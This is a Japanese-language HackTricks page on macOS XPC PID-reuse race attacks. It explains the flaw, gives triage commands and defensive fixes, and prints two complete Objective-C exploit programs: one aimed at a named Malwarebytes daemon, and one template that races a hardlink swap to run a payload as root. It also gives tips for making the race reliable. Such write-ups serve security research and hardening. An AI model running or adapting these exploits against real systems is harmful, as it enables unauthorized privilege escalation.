# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOSのPID再利用

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID再利用

macOSの**XPCサービス**が、受信したメッセージに結び付けられた資格情報を使わず、**PID**を解決して呼び出し元を認証する場合、PID再利用攻撃に対して脆弱な可能性があります。実用的な手法は、PID名前空間が一巡するのを待つことではありません。攻撃者はXPCリクエストを送信し、直ちに`POSIX_SPAWN_SETEXEC`を指定して **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** を呼び出し、攻撃者のプロセスイメージを**PIDを維持したまま許可されたバイナリに置き換えます**。<sup>[[1]](#references)[[2]](#references)</sup>

サーバーがリクエストをキューから取り出してから、その数値PIDをコード署名、エンタイトルメント、パス、または親プロセスのチェックのために実行中のプロセスへ解決する場合、メッセージを送信したプロセスではなく、置き換え後のバイナリを認識します。`POSIX_SPAWN_START_SUSPENDED`を使うと、サーバーがチェックを行う間、信頼された置き換え後のプロセスを実行可能な安定した状態に保てます。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>実際に競合するもの

脆弱性のある一連の処理は、単に「PIDは重複し得る」ということではなく、**メッセージの識別情報に関するTOCTOU**です。<sup>[[1]](#references)[[2]](#references)</sup>

1. 攻撃者のプロセスがXPC接続を確立または再開し、特権付きリクエストをキューに入れます。
2. サービスが接続のPIDを`SecCodeRef`などのプロセスオブジェクトに変換する前に、攻撃者は`POSIX_SPAWN_SETEXEC`を使って、同じプロセスを承認済みの実行ファイルで置き換えます。
3. サービスは、そのPIDに現在ひも付いている承認済みイメージを検証し、その後、すでにキューに入っている攻撃者制御のリクエストをディスパッチします。

認可データフローにPIDへの変換が含まれている場合は注意が必要です。たとえば、`-[NSXPCConnection processIdentifier]`、`xpc_connection_get_pid`、または`audit_token_to_pid`の後に`SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`を呼び出すケース、`proc_pidpath`、`NSRunningApplication(processIdentifier:)`、または独自の署名検証器を使うケースです。ログ記録だけに使われるPIDでは不十分です。それが許可／拒否の判断に使われていることを確認してください。エラー処理の経路も調べてください。監査トークンによる検索を最初に試し、失敗時に**PIDへフォールバックする**と、同じ競合が再び発生します。このフォールバックのパターンは、Integoの特権付きXPCサービスを対象とした2026年の分析で確認されました。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>静的・動的解析による迅速なトリアージ

接続ハンドラーから調査を始め、PIDを生成する各呼び出しから、コード署名、エンタイトルメント、実行ファイルのパス、またはバージョンのチェックまでを追跡します。以下のコマンドを使うと、調査対象のヘルパーを手早く一次解析できます。シンボルが削除されたバイナリでも、インポートされたシンボル、Objective-Cセレクター、診断文字列が見つかることはよくあります。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

制御されたテストでは、PIDの取得元と検証器の両方にブレークポイントを設定するか、フックしてください。`xpc_connection_get_pid`や`-processIdentifier`への到達は手掛かりにすぎません。有用な証拠となるのは、リクエストの受信後に**同じ整数値**を使った後続の検索が行われることです。さらにFridaを使ってアプリケーション固有の検証器と特権付きセレクターをフックすれば、PIDの競合に勝ったときにセレクターが実行されるかどうかを測定できます。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>エクスプロイトの例

関数 **`shouldAcceptNewConnection`**、またはそれから呼び出される関数が **呼び出している** **`processIdentifier`** を呼び出し、**`auditToken`** を呼び出していない場合。これは、監査トークンではなく**プロセスの PID を検証している**可能性が非常に高いことを意味します。\
たとえば、（参考資料から引用した）この画像のようになります。<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

このエクスプロイトの例（こちらも参考資料から引用）を確認して、エクスプロイトの2つの部分を見てみましょう。<sup>[[1]](#references)</sup>

- 1つは**複数のフォークを生成する**もの
- **各フォーク**は、メッセージを送信した直後に **`posix_spawn`** を実行しながら、XPCサービスに **ペイロード** を**送信**します。

> [!CAUTION]
> Objective-Cプロセスから `fork()` を実行して競合させる場合は、エクスプロイトの起動時に `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` を環境変数として設定するか、`__objc_fork_ok` マーカーを埋め込んでください。
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
RCを悪用する子プロセスを起動するために、**`NSTasks`** と引数を使う最初の方法

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
この例では、**`fork`** を直接使って、**PID競合状態を悪用する子プロセス**を起動し、その後、**ハードリンクを介した別の競合状態**を悪用します。

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>競合を再現可能にする

以下の調整ポイントは、成功するPID再利用エクスプロイトや、最近の特権ヘルパーのテストで繰り返し見られます。<sup>[[1]](#references)[[3]](#references)</sup>

- リクエストを送信したら、すぐに `posix_spawn` を呼び出してください。返信を**待ってはいけません**。イメージの置き換え後にサーバーがPIDを検索する時点で、リクエストがすでにキューに入っている必要があります。
- `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED`はセットで使用してください。最初のフラグは競合中のプロセスのPIDを維持し、2番目のフラグは検証前に正規のターゲットが終了したり状態を変えたりするのを防ぎます。
- 短時間だけ動作する競合プロセスを複数使い、接続・リクエスト・execの一連の処理を最初から再試行してください。最適な数はターゲットによって異なります。子プロセスが多すぎるとサービスが遅くなり、競合のウィンドウがかえって狭まることがあります。
- 置き換えるものは、サーバーの**すべての**要件を満たす必要があります。可能であれば正規のクライアントバイナリを再利用し、まず `codesign -d -r- "/path/to/client.app"` で指定要件を確認してください。
- まず、無害なエクスポート済みセレクターか読み取り専用メソッドを呼び出してください。これにより、認証の突破と、その後の特権プリミティブの悪用に成功することを切り分けられます。

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>PIDブリッジを回避する

macOS 13以降では、Foundationが `-[NSXPCConnection setCodeSigningRequirement:]` を提供しています。ピア要件は一度だけ、`resume`より**前に**設定してください。不正な要件文字列を指定すると例外（またはSwiftの致命的エラー）が発生し、要件を満たさないピアからのメッセージを受信すると接続が無効になります。これにより、アプリケーションコードでPIDを解決することなく、XPCにピアのコードIDを強制できます。<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

macOS 26以降の最新の低レベルリスナーAPIでは、リスナーが非アクティブな間に `xpc_listener_set_peer_requirement` を使って、検証済みの `xpc_peer_requirement_t` を適用できます。要件を満たさないリクエストはXPCによって破棄されます。リスナーから作成されたピアセッションにはこの要件が**引き継がれない**ため、それらのセッションで特権操作を許可する場合は、適切なセッション要件も適用してください。<sup>[[7]](#references)</sup>

> [!WARNING]
> 監査トークンをコピーしてから、実際の `SecCode` 検索のためにPIDへ変換する方法で、この問題を「修正」しないでください。認可の判断まで監査トークンから得たIDを維持するか、最初から最後までXPCピア要件APIを使用してください。<sup>[[2]](#references)[[6]](#references)</sup> 接続全体に適用される監査トークンAPIには、別種の競合状態もあります。[macOS xpc_connection_get_audit_token攻撃](macos-xpc_connection_get_audit_token-attack.md)で解説しています。

## <span class="translation-source-anchor" id="other-examples"></span>その他の例

- [**Intego X9：macOSアンチウイルスがPIDを信頼すべきでない理由**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - PIDでクライアントを認証していたウイルス対策ソフトの特権ヘルパーに対するLPE。<sup>[[3]](#references)</sup>
- [**macOSでの権限昇格を狙ったGOG Galaxy XPCサービスの悪用**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe再び（パートII）**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [XPCの悪用を学ぶ - パート2：PIDにはノーと言おう!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [PIDを信頼するな!単純なロジックバグの実例とその見つけ方 - Samuel Groß（WarCon 2018）](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9：macOSアンチウイルスがPIDを信頼すべきでない理由](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [macOSでの権限昇格を狙ったGOG Galaxy XPCサービスの悪用](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe再び（パートII）](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
